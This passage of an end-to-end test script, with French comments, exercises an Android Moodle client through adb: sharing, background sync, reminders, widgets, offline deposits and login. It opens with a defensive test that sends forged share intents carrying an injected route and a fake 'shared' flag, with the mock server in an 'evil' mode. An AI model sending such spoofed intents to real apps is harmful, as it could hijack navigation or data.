      startActivity('ShareActivity', '-a', 'android.intent.action.VIEW', '-d', 'content://media/external/file/1', '--es', 'route', "'#/a/1010'");
      await sleep(2000);
      check('activité de partage : autre action ignorée', !(await p.js(`!!${shareSheet}`)) && sharedCopies().length === 0 && await p.js('location.hash') === '#/', await p.js('location.hash'));
      startActivity('ShareActivity', '-a', 'android.intent.action.SEND', '-t', 'text/plain', '--es', 'android.intent.extra.TEXT', 'bonjour', '--es', 'route', "'#/a/1010'");
      await sleep(2500);
      check('partage sans fichier : dit, route ignorée', /aucun fichier/.test(await sheetText(p)) && !(await p.js('location.hash')).startsWith('#/a/'), await sheetText(p));
      await closeShare(p);
      startActivity('MainActivity', '--ez', 'shared', 'true');
      await sleep(1500);
      check('faux signal de partage à l\'appli : rien', !(await p.js(`!!${shareSheet}`)), await sheetText(p));

      const intact = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>o.setup.tokenSet && !o.sync.error)');
      check('jeton toujours valable et lié au bon site après les attaques', intact === true, String(intact));
      p.close();
    } finally { await fetch(`${MOCK}/__evil?on=0`); }
  },
  async arriereplan() {
    console.log('== Étape 6 : synchro en arrière-plan (Worker Kotlin) et rappels natifs');
    tryAdb('shell', 'pm', 'grant', PKG, 'android.permission.POST_NOTIFICATIONS');
    // Alarmes à l'heure exacte (Réglages → « Rappels à l'heure exacte ») : sans elles, Android peut décaler de plusieurs minutes.
    tryAdb('shell', 'appops', 'set', PKG, 'SCHEDULE_EXACT_ALARM', 'allow');
    let p = await launch(); await settled(p);
    await syncNow(p);
    // Trois devoirs dont le rappel « 3 h avant » tombe dans trois minutes : un sera rendu ailleurs entre-temps, un rendu en équipe
    // par un camarade (remise du groupe, lue par le Worker dans teamsubmission), un reste à rendre. Le Worker refait leurs rappels.
    const trio = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>o.assignments.filter(a=>a.state==="non_rendu"&&a.duedate>Date.now()/1000).slice(0,3).map(a=>({id:a.id,name:a.name,due:a.duedate})))');
    const [rendu, ouvert, equipe] = trio.map((a) => a.id);
    const at = Math.floor(Date.now() / 1000) + 180;
    const setDue = (id, ts) => fetch(`${MOCK}/__prof?assign=${id}&due=${(ts - Math.floor(Date.now() / 1000)) / 3600}`);
    for (const a of trio) await setDue(a.id, at + 3 * 3600);
    await syncNow(p);
    await fetch(`${MOCK}/__setsub?assign=${rendu}&files=rendu-sur-le-site.pdf`);
    await fetch(`${MOCK}/__assignopts?assign=${equipe}&team=1`);
    await fetch(`${MOCK}/__setsub?assign=${equipe}&files=rendu-en-equipe.pdf`);
    await fetch(`${MOCK}/__newassign`);
    const before = (await (await fetch(`${MOCK}/__stats`)).json()).calls;
    await p.js('Capacitor.Plugins.Ecampus.runBackgroundNow()');
    p.close();
    adb('shell', 'input', 'keyevent', 'KEYCODE_HOME');
    // Le Worker relit jusqu'à 40 états de dépôt un par un : un passage dure jusqu'à une minute. L'alerte part à la fin ;
    // on compte les alertes « Nouveau devoir » (une plus ancienne peut déjà être affichée).
    const newCount = (n) => n.split('android.title=String (Nouveau devoir)').length - 1;
    let notes = adb('shell', 'dumpsys', 'notification', '--noredact');
    const n0 = newCount(notes);
    for (let i = 0; i < 45 && newCount(notes) <= n0; i++) { await sleep(2000); notes = adb('shell', 'dumpsys', 'notification', '--noredact'); }
    const after = (await (await fetch(`${MOCK}/__stats`)).json()).calls;
    check(`le Worker a interrogé eCampus appli fermée (${after - before} appels)`, after > before, `${before} -> ${after}`);
    check('alerte « Nouveau devoir » envoyée par le Worker', newCount(notes) > n0 && /à rendre le/.test(notes), 'absente');
    // Relevé 10 s après l'heure des rappels.
    await sleep(Math.max(0, (at + 10) * 1000 - Date.now()));
    const fired = adb('shell', 'dumpsys', 'notification', '--noredact');
    const rang = (id) => fired.includes(`À rendre dans 3 heures : ${trio.find((a) => a.id === id).name}`);
    check('rappel du devoir non rendu affiché', rang(ouvert), 'absent');
    check('rappel du devoir rendu entre-temps NON affiché', !rang(rendu), 'affiché à tort');
    check('rappel du devoir rendu en équipe par un camarade NON affiché', !rang(equipe), 'affiché à tort');
    p = await launch(5000);
    const ov = await p.js(`fetch("/api/overview").then(r=>r.json()).then(o=>({etat:o.assignments.find(a=>a.id===${rendu})?.state, bg:o.sync.background}))`);
    check(`l'appli rouverte voit le dépôt fait ailleurs (${JSON.stringify(ov)})`, ov.etat === 'rendu' && ov.bg > 0, JSON.stringify(ov));
    p.close();
    await fetch(`${MOCK}/__assignopts?assign=${equipe}`);
    await fetch(`${MOCK}/__setsub?assign=${equipe}`);
    for (const a of trio) await setDue(a.id, a.due);
  },
  // Sans « Rappels à l'heure exacte », Android sonne en retard : une synchro qui refait les rappels entre l'heure prévue et la
  // sonnerie ne doit pas perdre celui qui attend.
  async rappeltardif() {
    console.log('== Rappel en retard (alarme inexacte) et rappels refaits pendant l\'attente');
    tryAdb('shell', 'pm', 'grant', PKG, 'android.permission.POST_NOTIFICATIONS');
    adb('shell', 'appops', 'set', PKG, 'SCHEDULE_EXACT_ALARM', 'deny');
    try {
      // La synchro du démarrage refait les rappels juste après sa fin : le nôtre est posé ensuite.
      const p = await launch(); await settled(p); await sleep(10000);
      const title = `Rappel tardif ${Date.now()}`;
      const at = Math.floor(Date.now() / 1000) + 60;
      const shown = () => adb('shell', 'dumpsys', 'notification', '--noredact').includes(title);
      await p.js(`Capacitor.Plugins.Ecampus.setReminders({items:[{id:904,at:${at},title:${JSON.stringify(title)},body:"x",route:"#/"}]})`);
      await sleep((at - 3) * 1000 - Date.now());
      const waiting = alarms();
      await sleep((at + 3) * 1000 - Date.now());
      check(`rappel encore programmé avant l'heure (${waiting} alarme)`, waiting > 0, 'annulé par la synchro du démarrage');
      check('heure passée, rappel pas encore sonné', !shown(), 'déjà sonné : retard non provoqué');
      await p.js('Capacitor.Plugins.Ecampus.setReminders({items:[]})');
      for (let i = 0; i < 45 && !shown(); i++) await sleep(2000);
      check('rappel en retard affiché malgré les rappels refaits', shown(), 'perdu');
      p.close();
    } finally { adb('shell', 'appops', 'set', PKG, 'SCHEDULE_EXACT_ALARM', 'allow'); }
  },
  async partage() {
    console.log('== Partager vers Campuni : un et plusieurs fichiers, abandon, fichier disparu, rotation');
    const stamp = Date.now();
    const [a, b] = [`partage-a-${stamp}.pdf`, `partage-b-${stamp}.pdf`];
    pushDownloads({ [a]: 'un', [b]: 'deux' });
    // Appli fermée au moment du partage.
    let p = await launch(); await settled(p); p.close();
    adb('shell', 'am', 'force-stop', PKG);
    let err = await shareFiles([a]);
    p = await page();
    check('partage d\'un fichier, appli fermée : la feuille demande le devoir', !err && await p.until(`${shareSheet}?.querySelector(".targets button")`, 30000), err ?? await sheetText(p));
    check('un seul fichier copié, listé sur la feuille', sharedCopies().length === 1 && (await sheetText(p)).includes(a), JSON.stringify(sharedCopies()));
    const before = await mockSaved();
    await sleep(1200); // feuille en place : son entrée est lente sur l'émulateur
    check('devoir touché', await p.tap(`${shareSheet}.querySelector(".targets button")`), await sheetText(p));
    await p.until('location.hash.startsWith("#/a/") && document.querySelector(".file.new")', 20000);
    const id = Number((await p.js('location.hash')).split('/')[2]);
    check(`fiche du devoir ${id} ouverte, fichier au dépôt préparé`, id > 0 && await p.js(`document.querySelectorAll(".file.new").length`) === 1, await p.js('location.hash'));
    check('rien envoyé à eCampus', await mockSaved() === before && sharedCopies().length === 0, `${before} -> ${await mockSaved()} ; ${sharedCopies()}`);
    await closeShare(p, id);

    // Appli ouverte sur un autre écran.
    await p.js('location.hash="#/calendar"'); await sleep(800);
    err = await shareFiles([a, b]);
    check('partage de deux fichiers, appli ouverte : feuille affichée', !err && await p.until(`${shareSheet}?.querySelector(".targets button")`, 20000), err ?? await sheetText(p));
    check('l\'écran ouvert reste dessous', await p.js('location.hash') === '#/calendar', await p.js('location.hash'));
    check('les deux fichiers listés', (await sheetText(p)).includes(a) && (await sheetText(p)).includes(b) && sharedCopies().length === 2, await sheetText(p));
    if (adb('shell', 'getprop', 'ro.boot.qemu.avd_name').trim() !== 'ecampus-atd') {
      try {
        adb('shell', 'settings', 'put', 'system', 'accelerometer_rotation', '0');
        adb('shell', 'settings', 'put', 'system', 'user_rotation', '1');
        await p.until('innerWidth > innerHeight', 20000); await sleep(1500);
        check('rotation : une seule feuille, deux copies', await p.js(`document.querySelectorAll("dialog[aria-label=\\"Ajouter à un devoir\\"][open]").length`) === 1 && sharedCopies().length === 2, JSON.stringify(sharedCopies()));
      } finally { adb('shell', 'settings', 'put', 'system', 'user_rotation', '0'); await sleep(2000); }
    }
    await p.tap(`${shareSheet}.querySelector(".tbtn")`); await sleep(1500);
    check('abandon : aucune copie ne reste', sharedCopies().length === 0 && !(await p.js(`!!${shareSheet}`)), JSON.stringify(sharedCopies()));

    // Fichier disparu entre le partage et la lecture.
    startActivity('ShareActivity', '-a', 'android.intent.action.SEND', '-t', 'application/pdf', '--eu', 'android.intent.extra.STREAM', 'content://media/external/file/999999999');
    await sleep(3000);
    check('fichier disparu : dit, rien gardé', /Impossible de lire/.test(await sheetText(p)) && sharedCopies().length === 0, await sheetText(p));
    await closeShare(p);

    // Aucun compte.
    await p.js('fetch("/api/auth/logout",{method:"POST"})'); await sleep(1000);
    await shareFiles([a]);
    check('pas connecté : dit, rien copié', /Connecte-toi/.test(await sheetText(p)) && sharedCopies().length === 0, await sheetText(p));
    await closeShare(p);
    p.close();
    await CASES.connexion();
  },
  // Thème et mode choisis dans les Réglages : couleurs de l'appli, du widget, et choix gardé après un arrêt forcé.
  async themes() {
    console.log('== Thèmes : appli, widget, arrêt forcé');
    let p = await launch(); await settled(p);
    const look = 'JSON.stringify([document.documentElement.dataset.palette, document.documentElement.dataset.theme, getComputedStyle(document.body).backgroundColor])';
    const pick = async (palette, mode) => {
      await openSettings(p); await sleep(800);
      await p.js(`document.querySelector("dialog[open] input[name=palette][value=${palette}]").scrollIntoView({block:"center"})`); await sleep(400);
      await p.tap(`document.querySelector("dialog[open] input[name=palette][value=${palette}]")`); await sleep(500);
      await p.tap(button(`/^${mode}$/`)); await sleep(900);
      await p.js('document.querySelector("dialog[open]")?.close()'); await sleep(900);
    };
    const wanted = { beton: ['236, 234, 230', '18, 18, 17'], lagon: ['227, 236, 238', '13, 20, 22'], lavande: ['235, 232, 242', '19, 17, 26'], rose: ['243, 232, 236', '23, 17, 20'], encre: ['242, 242, 242', '0, 0, 0'] };
    try {
      await placeWidget(320, 260);
      for (const [palette, [light, dark]] of Object.entries(wanted)) {
        for (const [mode, name, rgb] of [['Clair', 'light', light], ['Sombre', 'dark', dark]]) {
          // Synchro du démarrage finie : le choix attend son tour derrière elle, et l'arrêt forcé suit de deux secondes.
          p.close(); p = await launch(3500); await settled(p);
          await pick(palette, mode);
          const want = JSON.stringify([palette, name, `rgb(${rgb})`]);
          check(`${palette}, ${mode.toLowerCase()} : appliqué`, await p.js(look) === want, await p.js(look));
          p.close(); p = await launch(3500);
          // La WebView écrit localStorage en différé : la première image peut montrer l'ancien mode, le choix gardé en base suit.
          const first = await p.js(look);
          const kept = await p.until(`${look} === ${JSON.stringify(want)}`, 10000);
          check(`${palette}, ${mode.toLowerCase()} : gardé après un arrêt forcé${first === want ? '' : ' (après la première image)'}`, kept, await p.js(look));
          const bars = adb('shell', 'dumpsys', 'window', 'windows').split(/Window #\d+/).find((w) => w.includes(`${PKG}/io.github.sphyserx.ecampus.MainActivity`)) ?? '';
          check(`${palette}, ${mode.toLowerCase()} : icônes des barres système lisibles`, /LIGHT_STATUS_BARS/.test(bars) === (name === 'light') && /LIGHT_NAVIGATION_BARS/.test(bars) === (name === 'light'), bars.match(/apr=[^\n}]*/)?.[0] ?? 'absentes');
          await showWidget(); await widgetShot(`widget-${palette}-${name}`);
        }
      }
    } finally { removeWidget(); }
    p.close(); p = await launch(3500);
    await pick('beton', 'Auto');
    p.close();
  },
  async widget() {
    console.log('== Widget posé, rafraîchi, touché');
    let p = await launch(); await settled(p);
    await syncNow(p);
    try {
      await placeWidget(320, 260); await widgetShot('widget-grand');
      let shown = widgetNodes();
      const names = await p.js(nextTitles);
      check(`grand : les trois prochaines échéances (${names.join(' | ')})`, names.every((n) => shown.some((x) => x.text === n)), JSON.stringify(shown.map((x) => x.text || x.desc)));
      check('heure de la dernière synchro', shown.some((x) => /^à jour /.test(x.text)), JSON.stringify(shown.map((x) => x.text)));
      check('chaque ligne se lit en une phrase', names.every((n) => shown.some((x) => x.desc.startsWith(`${n}, `) && /à rendre .* à \d+h\d\d, dans /.test(x.desc))), JSON.stringify(shown.map((x) => x.desc).filter(Boolean)));

      // Une tâche ajoutée puis faite dans l'appli : le widget suit.
      const title = `Tâche du widget ${Date.now()}`;
      const soon = new Date(Date.now() + 2 * 3600e3);
      const parts = Object.fromEntries(new Intl.DateTimeFormat('fr-CA', { timeZone: 'Europe/Paris', year: 'numeric', month: '2-digit', day: '2-digit', hour: '2-digit', minute: '2-digit', hourCycle: 'h23' }).formatToParts(soon).map((x) => [x.type, x.value]));
      p.close(); p = await launch();
      await p.js(`fetch("/api/tasks",{method:"POST",body:JSON.stringify({title:${JSON.stringify(title)},date:"${parts.year}-${parts.month}-${parts.day}",time:"${parts.hour}:${parts.minute}"})})`);
      await sleep(2000);
      await showWidget();
      shown = widgetNodes();
      const row = shown.find((x) => x.desc.startsWith(`${title}, `));
      check('tâche ajoutée : sur le widget', !!row, JSON.stringify(shown.map((x) => x.desc || x.text)));
      // Toucher la ligne ouvre la feuille de la tâche.
      if (row) tapAt(row);
      await sleep(3000);
      check('ligne touchée : la feuille de la tâche s\'ouvre', await p.js(`document.querySelector("dialog.sheet[open] input")?.value === ${JSON.stringify(title)}`), await p.js('location.hash'));
      const ref = await p.js(`fetch("/api/overview").then(r=>r.json()).then(o=>o.personal.find(t=>t.name===${JSON.stringify(title)})?.ref)`);
      await p.js(`fetch("/api/done/perso/${ref}",{method:"PUT",body:'{"done":true}'})`);
      await sleep(2000);
      await showWidget();
      check('« Fait » : retirée du widget', !widgetNodes().some((x) => (x.desc || x.text).startsWith(title)), 'encore affichée');
      await p.js(`fetch("/api/tasks/${ref}",{method:"DELETE"})`);

      // Emploi du temps ajouté : le grand widget montre aussi le prochain cours, qui ouvre l'agenda à son jour.
      const ical = await p.js(`fetch("/api/settings/ical",{method:"PUT",body:JSON.stringify({url:"${SITE}/cal/ical/G1-FICTIF/schedule.ics?encours=1"})}).then(async r=>r.status+" "+await r.text())`);
      await syncNow(p); await sleep(1500);
      await showWidget(); await widgetShot('widget-cours');
      const lesson = widgetNodes().find((x) => x.desc.startsWith('Prochain cours, '));
      check(`prochain cours sur le widget, pas celui déjà commencé (${lesson?.desc})`, !!lesson && !/en cours|R1\.01/.test(lesson.desc), ical);
      if (lesson) tapAt(lesson);
      await sleep(3000);
      check('cours touché : agenda ouvert', await p.js('location.hash') === '#/calendar', await p.js('location.hash'));
      await p.js('fetch("/api/settings/ical",{method:"PUT",body:JSON.stringify({url:""})})');

      // Petit : la prochaine seule ; la toucher ouvre le devoir.
      await placeWidget(160, 160); await widgetShot('widget-petit');
      shown = widgetNodes();
      check('petit : la prochaine échéance seule, délai en grand', shown.some((x) => x.text === names[0]) && !shown.some((x) => x.text === names[1]) && shown.some((x) => /^\d+ (j|h|min)$/.test(x.text)), JSON.stringify(shown.map((x) => x.text)));
      await placeWidget(320, 150); await widgetShot('widget-large');
      shown = widgetNodes();
      check('large : les deux prochaines', names.slice(0, 2).every((n) => shown.some((x) => x.text === n)) && !shown.some((x) => x.text === names[2]), JSON.stringify(shown.map((x) => x.text)));

      // Déconnecté : jamais un widget vide.
      p.close(); p = await launch();
      await p.js('fetch("/api/auth/logout",{method:"POST"})');
      await sleep(2000);
      await showWidget(); await widgetShot('widget-deconnecte');
      check('déconnexion : « Pas connecté »', widgetNodes().some((x) => x.text === 'Pas connecté'), JSON.stringify(widgetNodes().map((x) => x.text)));
    } finally { removeWidget(); }
    p.close();
    await CASES.connexion();
  },
  async depot() {
    console.log('== Étape 5 : dépôt préparé hors ligne, envoyé en natif, vérifié');
    const id = 1060;
    const name = `rapport-${Date.now()}.pdf`;
    await fetch(`${MOCK}/__setsub?assign=${id}&files=ancien.pdf`);
    let p = await launch(); await settled(p);

    // Reste d'un passage précédent effacé, puis synchro attendue jusqu'au bout : l'appli connaît « ancien.pdf ».
    await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
    await syncNow(p);
    const dep = (path, method = 'GET', b) => p.js(`fetch("/api/assignments/${id}/deposit${path}",{method:"${method}"${b ? `,body:${JSON.stringify(JSON.stringify(b))}` : ''}}).then(async r=>({status:r.status,...(await r.json())}))`);
    p.close();
    airplane(true); await sleep(3000);
    try {
      p = await launch(4000);
      // Fichier « choisi » : écrit dans le dossier de l'appli ouverte, comme le fait le sélecteur natif (au démarrage,
      // l'appli efface les copies qu'aucun dépôt préparé ne référence).
      // adb shell recolle ses arguments : la commande part en une seule chaîne, citée pour le shell de l'appareil.
      adb('shell', `run-as ${PKG} sh -c "mkdir -p files/depots/${id} && printf 'mon travail' > files/depots/${id}/${name}"`);
      const prep = await dep('/files', 'POST', { files: [{ path: `depots/${id}/${name}`, name, size: 11 }] });
      check('dépôt préparé en mode avion', prep.status === 200 && prep.pending?.files.length === 1, JSON.stringify(prep).slice(0, 200));
      const ov = await p.js(`fetch("/api/overview").then(r=>r.json()).then(o=>o.assignments.find(a=>a.id===${id})?.pending)`);
      check('« PAS ENCORE RENDU » dans la liste', ov === true, String(ov));
      const off = await dep('/check', 'POST');
      check('hors ligne : rien ne part', off.status === 502, JSON.stringify(off).slice(0, 200));
      p.close();
    } finally { airplane(false); await sleep(5000); }
    const before = (await (await fetch(`${MOCK}/__stats`)).json()).saved;
    p = await launch(4000); await settled(p);
    const after1 = (await (await fetch(`${MOCK}/__stats`)).json()).saved;
    check('retour du réseau : aucun envoi automatique', after1 === before, `${before} -> ${after1}`);
    const chk = await dep('/check', 'POST');
    const sent = await dep('/send', 'POST', { seen: chk.server.map((f) => f.name) });
    check(`envoi natif et vérification (${JSON.stringify(sent.actual?.map((f) => f.name))})`, sent.ok === true && sent.actual.length === 2, JSON.stringify(sent).slice(0, 300));
    const gone = await dep('');
    check('dépôt préparé effacé du téléphone après vérification', gone.pending === null, JSON.stringify(gone).slice(0, 200));
    p.close();
  },
  // Dépôt de bout en bout par l'interface, comme un humain : bouton de l'écran, vrai sélecteur Android (DocumentsUI) sur des
  // fichiers aux noms piégés posés dans Téléchargements, feuille de confirmation, puis contenu reçu par le faux eCampus.
  async depotui() {
    console.log('== Dépôt par l\'interface : bouton, sélecteur Android, noms piégés, confirmation');
    const id = 1061;
    const files = { 'été.pdf': 'premier fichier été', 'ôté.pdf': 'second fichier ôté, plus long', "Capture d'écran.pdf": 'capture' };
    const long = `${'compte-rendu-de-travaux-pratiques-'.repeat(7)}final.pdf`;
    pushDownloads({ ...files, [long]: 'nom long' });
    await fetch(`${MOCK}/__setsub?assign=${id}&files=`);
    const p = await launch(); await settled(p);
    await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
    await syncNow(p); await settled(p);
    await openAssignment(p, id);
    const deposit = () => p.js(`fetch("/api/assignments/${id}/deposit").then(r=>r.json())`);
    // Attend que l'écran montre n fichiers ajoutés et « Envoyer » actif ; relève le message affiché entre-temps.
    let toast = '';
    const waitFiles = async (n) => {
      const t0 = Date.now();
      for (let i = 0; i < 60; i++) {
        await sleep(300);
        toast = (await p.js('document.querySelector(".toast.on")?.textContent ?? ""')) || toast;
        if ((await p.js('document.querySelectorAll(".file.new").length')) >= n && (await p.js(`!!${button('/^Envoyer$/')}`))) break;
      }
      console.log(`       écran à jour en ${Date.now() - t0} ms`);
      return deposit();
    };

    check('bouton « Ajouter des fichiers » touché', await p.tap(button('/^Ajouter des fichiers$/')), 'absent');
    let err = await pickInDocumentsUI(Object.keys(files));
    check('trois fichiers choisis dans DocumentsUI', !err, err);
    let dep = await waitFiles(3);
    const got = (dep.pending?.files ?? []).map((f) => [f.name, f.size]).sort();
    const want = [["Capture décran.pdf", 7], ['été.pdf', Buffer.byteLength(files['été.pdf'])], ['ôté.pdf', Buffer.byteLength(files['ôté.pdf'])]].sort();
    check(`noms nettoyés comme Moodle, une copie par fichier (${JSON.stringify(got)})`, JSON.stringify(got) === JSON.stringify(want), JSON.stringify(got));
    check(`nom final dit à l'utilisateur (« ${toast} »)`, /Capture décran\.pdf/.test(toast), toast);

    check('« Envoyer » touché', await p.tap(button('/^Envoyer$/')), 'absent');
    let sheet = '';
    for (let i = 0; i < 20 && !/Confirmer le dépôt/.test(sheet); i++) { await sleep(500); sheet = await p.js('document.querySelector("dialog.sheet[open]")?.innerText ?? ""'); }
    check('feuille de confirmation : les trois fichiers annoncés « Ajouté »', ['Capture décran.pdf', 'été.pdf', 'ôté.pdf'].every((n) => sheet.includes(`Ajouté : ${n}`)), sheet.replace(/\s+/g, ' ').slice(0, 300));
    const before = (await (await fetch(`${MOCK}/__saved`)).json()).length;
    check('« Confirmer le dépôt » touché', await p.tap(button('/^Confirmer le dépôt$/')), 'absent');
    let ok = '';
    for (let i = 0; i < 40 && !ok; i++) { await sleep(500); ok = await p.js('document.querySelector(".okbox")?.innerText ?? document.querySelector(".deposit .problem")?.innerText ?? ""'); }
    check(`résultat affiché (« ${ok.replace(/\s+/g, ' ').slice(0, 160)} »)`, /bien reçu/.test(ok), ok);
    const saved = (await (await fetch(`${MOCK}/__saved`)).json()).slice(before).filter((x) => x.assign === id).at(-1);
    const rec = (saved?.files ?? []).map((f) => [f.name, f.size]).sort();
    check(`faux eCampus : bons noms et bons contenus reçus (${JSON.stringify(rec)})`, JSON.stringify(rec) === JSON.stringify(want), JSON.stringify(rec));

    // Nom très long (247 caractères) : accepté par Moodle, il doit être copié puis préparé.
    await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
    await openAssignment(p, id);
    check('bouton « Ajouter des fichiers » touché (nom long)', await p.tap(button('/^Ajouter des fichiers$/')), 'absent');
    err = await pickInDocumentsUI([long]);
    check('fichier au nom long choisi', !err, err);
    dep = await waitFiles(1);
    const shown = await p.js('document.querySelector(".problem")?.textContent ?? ""');
    check(`fichier au nom long préparé (${dep.pending?.files.length ?? 0} fichier, erreur « ${shown} »)`, dep.pending?.files[0]?.name === long, shown || JSON.stringify(dep).slice(0, 200));
    // Deux fichiers d'eCampus retirés, le troisième gardé : retéléchargé par le natif puis renvoyé avec le nouveau.
    for (const n of ['été.pdf', 'ôté.pdf']) { check(`« Retirer ${n} » touché`, await p.tap(sel(`button[aria-label="Retirer ${n}"]`)), 'absent'); await sleep(1200); }
    check('« Envoyer » touché (second dépôt)', await p.tap(button('/^Envoyer$/')), 'absent');
    sheet = '';
    for (let i = 0; i < 20 && !/Confirmer le dépôt/.test(sheet); i++) { await sleep(500); sheet = await p.js('document.querySelector("dialog.sheet[open]")?.innerText ?? ""'); }
    check('feuille : deux retirés, un gardé, un ajouté', /Retiré : été\.pdf/.test(sheet) && /Retiré : ôté\.pdf/.test(sheet) && /Gardé : Capture décran\.pdf/.test(sheet) && sheet.includes(`Ajouté : ${long}`), sheet.replace(/\s+/g, ' ').slice(0, 400));
    const before2 = (await (await fetch(`${MOCK}/__saved`)).json()).length;
    check('« Confirmer le dépôt » touché (second dépôt)', await p.tap(button('/^Confirmer le dépôt$/')), 'absent');
    ok = '';
    for (let i = 0; i < 40 && !ok; i++) { await sleep(500); ok = await p.js('document.querySelector(".okbox")?.innerText ?? ""'); }
    const saved2 = (await (await fetch(`${MOCK}/__saved`)).json()).slice(before2).filter((x) => x.assign === id).at(-1);
    const rec2 = (saved2?.files ?? []).map((f) => [f.name, f.size]).sort();
    check(`fichier gardé retéléchargé puis renvoyé avec le nouveau (${JSON.stringify(rec2)})`, /bien reçu/.test(ok) && JSON.stringify(rec2) === JSON.stringify([['Capture décran.pdf', 7], [long, 8]].sort()), `${ok} ${JSON.stringify(rec2)}`);
    p.close();
  },
  // Retirer tous les fichiers, par l'interface : annulé d'abord, puis confirmé ; l'effet est relu sur le faux eCampus.
  async retrait() {
    console.log('== Retirer tous les fichiers : bouton rouge, confirmation, remise effacée ; texte gardé, équipe refusée');
    const last = async (id) => (await (await fetch(`${MOCK}/__saved`)).json()).filter((x) => x.assign === id).at(-1);
    await fetch(`${MOCK}/__setsub?assign=1051&files=rapport.pdf,annexe.pdf`);
    await fetch(`${MOCK}/__assignopts?assign=1041&text=1`); await fetch(`${MOCK}/__setsub?assign=1041&files=rapport.pdf&text=${encodeURIComponent('<p>Ma réponse</p>')}`);
    await fetch(`${MOCK}/__assignopts?assign=1031&team=1`); await fetch(`${MOCK}/__setsub?assign=1031&files=equipe.pdf`);
    const p = await launch(); await settled(p);
    for (const id of [1051, 1041, 1031]) await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
    await syncNow(p); await settled(p);
    const sheet = () => p.js('document.querySelector("dialog.sheet[open]")?.innerText ?? ""');
    // Ouvre le devoir, touche « Retirer » sur chaque fichier puis le bouton du bas ; rend le texte de la feuille.
    const prepare = async (id, names, label) => {
      await openAssignment(p, id);
      for (const n of names) { check(`« Retirer ${n} » touché`, await p.tap(sel(`button[aria-label="Retirer ${n}"]`)), 'absent'); await sleep(1200); }
      check(`« ${label} » touché`, await p.tap(button(`/^${label}$/`)), 'absent');
      let t = ''; for (let i = 0; i < 30 && !/Sur eCampus maintenant/.test(t); i++) { await sleep(500); t = await sheet(); }
      return t;
    };
    const confirm = async () => {
      check('« Retirer » confirmé', await p.tap(button('/^Retirer$/')), 'absent');
      let t = ''; for (let i = 0; i < 40 && !t; i++) { await sleep(500); t = await p.js('document.querySelector(".okbox")?.innerText ?? ""'); }
      return t;
    };
    let t = await prepare(1051, ['rapport.pdf', 'annexe.pdf'], 'Retirer mon dépôt');
    check('confirmation : fichiers supprimés, devoir plus compté comme rendu', /supprimés d'eCampus/.test(t) && /ne comptera plus comme rendu/.test(t), t.replace(/\s+/g, ' ').slice(0, 300));
    check('« Annuler » touché', await p.tap(button('/^Annuler$/')), 'absent'); await sleep(1000);
    check('annulé : rien d\'effacé', (await last(1051)).files.length === 2, JSON.stringify(await last(1051)));
    check('« Retirer mon dépôt » touché de nouveau', await p.tap(button('/^Retirer mon dépôt$/')), 'absent');
    for (let i = 0; i < 30 && !/Sur eCampus maintenant/.test(await sheet()); i++) await sleep(500);
    t = await confirm();
    check(`résultat affiché (« ${t.trim()} »)`, /retiré d'eCampus/.test(t), t);
    check('faux eCampus : plus aucun fichier', (await last(1051)).files.length === 0, JSON.stringify(await last(1051)));
    const a = await p.js('fetch("/api/assignments/1051").then(r=>r.json()).then(d=>({state:d.state,n:d.submission.files.length}))');
    check(`devoir « non rendu » (${JSON.stringify(a)})`, a.state === 'non_rendu' && a.n === 0, JSON.stringify(a));
    await prepare(1041, ['rapport.pdf'], 'Retirer mes fichiers'); await confirm();
    const b = await p.js('fetch("/api/assignments/1041").then(r=>r.json()).then(d=>({state:d.state,n:d.submission.files.length,text:d.submission.text}))');
    check(`texte en ligne gardé (${JSON.stringify(b)})`, b.state === 'rendu' && b.n === 0 && /Ma réponse/.test(b.text ?? ''), JSON.stringify(b));
    t = await prepare(1031, ['equipe.pdf'], 'Retirer mon dépôt');
    check('équipe : expliqué, bouton inactif', /équipe/.test(t) && !(await p.js(`!!${button('/^Retirer$/')}`)), t.replace(/\s+/g, ' ').slice(0, 300));
    check('équipe : fichier intact', (await last(1031)).files.length === 1, JSON.stringify(await last(1031)));
    await p.js('fetch("/api/assignments/1031/deposit",{method:"DELETE"})');
    p.close();
  },
  // ---- Par l'interface, comme un humain : chaque méthode du pont natif déclenchée par un geste.
  // login, setToken, hasToken, clearToken, ws : déconnexion puis connexion par les boutons et la page de connexion.
  async connexionui() {
    console.log('== Interface : déconnexion puis connexion par les boutons et la page du site');
    let p = await launch(); await settled(p);
    const sheetOpen = () => p.js('!!document.querySelector("dialog[aria-label=\\"Connexion à eCampus\\"][open]")');
    if (await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>o.setup.tokenSet)')) {
      check('Réglages ouverts', await openSettings(p), 'feuille fermée');
      await sleep(1000);
      check('« Se déconnecter » touché', await p.tap(button('/^Se déconnecter$/')), 'absent');
      await sleep(800);
      check('« Tout effacer » confirmé', await p.tap(button('/^Tout effacer$/')), 'absent');
    }
    let o = null;
    for (let i = 0; i < 20; i++) { await sleep(500); o = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>({tok:o.setup.tokenSet,n:o.assignments.length}))'); if (!o.tok) break; }
    check(`déconnecté, données effacées (${JSON.stringify(o)})`, o.tok === false && o.n === 0, JSON.stringify(o));
    // Sans session, la feuille de connexion s'ouvre d'elle-même ; fermée, on la rouvre depuis les Réglages.
    await sleep(1500);
    if (!(await sheetOpen())) {
      check('Réglages ouverts (non connecté)', await openSettings(p), 'feuille fermée');
      await sleep(1000);
      check('« Se connecter » touché', await p.tap('[...document.querySelectorAll("dialog[open] button")].find(b=>/^Se connecter$/.test(b.textContent.trim()))'), 'absent');
    }
    // La feuille de connexion glisse depuis le bas : appui une fois l'animation finie, renouvelé si rien ne s'ouvre.
    const top = topActivity;
    let opened = false;
    for (let i = 0; i < 3 && !opened; i++) {
      await sleep(1500);
      await p.tap(button('/^Ouvrir la page de connexion$/'));
      for (let k = 0; k < 10 && !opened; k++) { await sleep(500); opened = /LoginActivity/.test(top()); }
    }
    check('« Ouvrir la page de connexion » touché, page du site ouverte', opened, top().trim());
    let l = await loginPage(SITE);
    const ready = await l.until('document.readyState==="complete" && document.querySelector("input[name=username]")');
    const idp = await l.js('!!document.querySelector(".login-identityprovider-btn")');
    if (ready && idp) {
